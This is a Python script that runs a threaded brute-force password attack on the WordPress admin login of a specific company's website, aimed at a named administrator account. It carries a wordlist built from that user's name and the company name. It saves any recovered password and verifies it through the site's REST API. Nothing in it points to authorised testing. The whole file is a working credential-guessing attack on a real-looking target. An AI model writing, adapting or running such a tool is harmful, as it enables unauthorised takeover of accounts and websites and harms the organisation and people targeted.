#!/usr/bin/env python3
"""
Tysons Limited - WordPress Admin Brute Force
Target: esanya (User ID: 1)
"""

import requests
import time
import json
import base64
import threading
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urljoin

class WordPressBruteForce:
    def __init__(self, target, username="esanya", max_threads=10):
        self.target = target
        self.username = username
        self.max_threads = max_threads
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1'
        })
        self.found = False
        self.found_password = None
        self.attempts = 0
        self.lock = threading.Lock()
        
    def get_wp_nonce(self):
        """Get WordPress login nonce"""
        try:
            response = self.session.get(f"{self.target}/wp-login.php", timeout=5)
            if 'wp-login.php' in response.text:
                # Extract nonce if exists
                import re
                match = re.search(r'name="_wpnonce" value="([^"]+)"', response.text)
                if match:
                    return match.group(1)
        except:
            pass
        return None
    
    def attempt_login(self, password):
        """Attempt login with specific password"""
        if self.found:
            return False
        
        login_url = f"{self.target}/wp-login.php"
        
        # Get nonce
        nonce = self.get_wp_nonce()
        
        data = {
            'log': self.username,
            'pwd': password,
            'wp-submit': 'Log In',
            'redirect_to': f"{self.target}/wp-admin/",
            'testcookie': '1'
        }
        
        if nonce:
            data['_wpnonce'] = nonce
        
        try:
            response = self.session.post(login_url, data=data, timeout=5, allow_redirects=False)
            
            with self.lock:
                self.attempts += 1
            
            # Check for successful login
            if response.status_code == 302:
                location = response.headers.get('Location', '')
                if 'wp-admin' in location:
                    with self.lock:
                        self.found = True
                        self.found_password = password
                    print(f"\n[!] SUCCESS! Password found: {password}")
                    return True
            
            # Check response for errors
            if 'incorrect' in response.text.lower() or 'error' in response.text.lower():
                if self.attempts % 50 == 0:
                    print(f"[*] Attempt {self.attempts}: Failed - {password}")
                return False
            
            # If we get 200 OK with login form, likely failed
            if 'login' in response.text.lower() and 'password' in response.text.lower():
                return False
            
            return False
            
        except requests.exceptions.Timeout:
            return False
        except requests.exceptions.ConnectionError:
            time.sleep(5)
            return False
        except Exception as e:
            print(f"[-] Error with {password}: {e}")
            return False
    
    def load_wordlist(self, wordlist_file):
        """Load passwords from wordlist file"""
        passwords = []
        try:
            with open(wordlist_file, 'r', encoding='utf-8') as f:
                for line in f:
                    pwd = line.strip()
                    if pwd and len(pwd) > 0:
                        passwords.append(pwd)
            print(f"[+] Loaded {len(passwords)} passwords from {wordlist_file}")
            return passwords
        except FileNotFoundError:
            print(f"[-] Wordlist file not found: {wordlist_file}")
            return self.get_default_wordlist()
    
    def get_default_wordlist(self):
        """Get default password wordlist"""
        return [
            # Common passwords
            'password', 'admin', '123456', '123456789', 'qwerty',
            'password123', 'admin123', 'qwerty123', '1q2w3e4r', 'letmein',
            
            # Username variations
            'esanya', 'Esanya', 'ESANYA',
            'esanya123', 'esanya2024', 'esanya!',
            'esanya@123', 'esanya#', 'esanya$',
            
            # Site-specific
            'tysons', 'Tysons', 'tysons2024',
            'tysonslimited', 'TysonsLimited', 'Tysons@2024',
            'tysons123', 'tysonske', 'TysonsKE',
            
            # Wordpress defaults
            'wordpress', 'wpadmin', 'wp_admin',
            'welcome', 'welcome123', 'changeme',
            
            # Common name-based
            'tyson', 'tyson123', 'tyson2024',
            'sanya', 'sanya123', 'sanya2024',
            
            # Year-based
            '2023', '2024', '2025',
            'esanya2023', 'esanya2025',
            'tysons2023', 'tysons2025',
            
            # Special characters
            'P@ssw0rd', 'Admin@123', 'Password@2024',
            'Tysons@2024!', 'Esanya@2024',
        ]
    
    def brute_force(self, password_list):
        """Execute brute force attack"""
        print(f"\n[+] Starting brute force for {self.username}")
        print(f"[+] Target: {self.target}")
        print(f"[+] Password list: {len(password_list)} passwords")
        print(f"[+] Threads: {self.max_threads}")
        print("[+] Press Ctrl+C to stop\n")
        
        start_time = time.time()
        
        # Use ThreadPoolExecutor for parallel processing
        with ThreadPoolExecutor(max_workers=self.max_threads) as executor:
            futures = {executor.submit(self.attempt_login, pwd): pwd for pwd in password_list}
            
            try:
                for future in as_completed(futures):
                    if self.found:
                        executor.shutdown(wait=False)
                        break
                    # Optional: progress update
                    if self.attempts % 10 == 0:
                        elapsed = time.time() - start_time
                        rate = self.attempts / elapsed if elapsed > 0 else 0
                        print(f"\r[*] Attempts: {self.attempts} | Rate: {rate:.1f}/s", end='')
            except KeyboardInterrupt:
                print("\n[!] Brute force interrupted by user")
                executor.shutdown(wait=False)
        
        elapsed = time.time() - start_time
        print(f"\n\n[+] Completed in {elapsed:.2f} seconds")
        print(f"[+] Total attempts: {self.attempts}")
        
        if self.found:
            print(f"\n[!] PASSWORD FOUND: {self.found_password}")
            return self.found_password
        else:
            print("\n[-] Password not found in wordlist")
            return None
    
    def save_results(self):
        """Save brute force results"""
        if self.found_password:
            with open('bruteforce_results.txt', 'w') as f:
                f.write(f"Target: {self.target}\n")
                f.write(f"Username: {self.username}\n")
                f.write(f"Password: {self.found_password}\n")
                f.write(f"Attempts: {self.attempts}\n")
                f.write(f"Timestamp: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
            print("[+] Results saved to bruteforce_results.txt")

def main():
    import sys
    
    target = "https://www.tysons.co.ke/properties"
    username = "esanya"
    wordlist = "wordlist.txt"  # Optional custom wordlist
    
    # Parse command line arguments
    if len(sys.argv) > 1:
        target = sys.argv[1]
    if len(sys.argv) > 2:
        username = sys.argv[2]
    if len(sys.argv) > 3:
        wordlist = sys.argv[3]
    
    # Create brute force instance
    bruter = WordPressBruteForce(target, username)
    
    # Load wordlist
    passwords = bruter.load_wordlist(wordlist)
    
    # Start brute force
    found_password = bruter.brute_force(passwords)
    
    if found_password:
        bruter.save_results()
        print(f"\n[!] Login URL: {target}/wp-admin/")
        print(f"[!] Username: {username}")
        print(f"[!] Password: {found_password}")
        
        # Verify the credentials
        print("\n[*] Verifying credentials...")
        auth = base64.b64encode(f"{username}:{found_password}".encode()).decode()
        response = requests.get(
            f"{target}/wp-json/wp/v2/users/1",
            headers={'Authorization': f'Basic {auth}'}
        )
        if response.status_code == 200:
            print("[+] Credentials verified!")
        else:
            print("[-] Credentials verification failed")
    else:
        print("\n[-] Brute force failed")
        print("[*] Try a larger wordlist or different usernames")

if __name__ == "__main__":
    main()
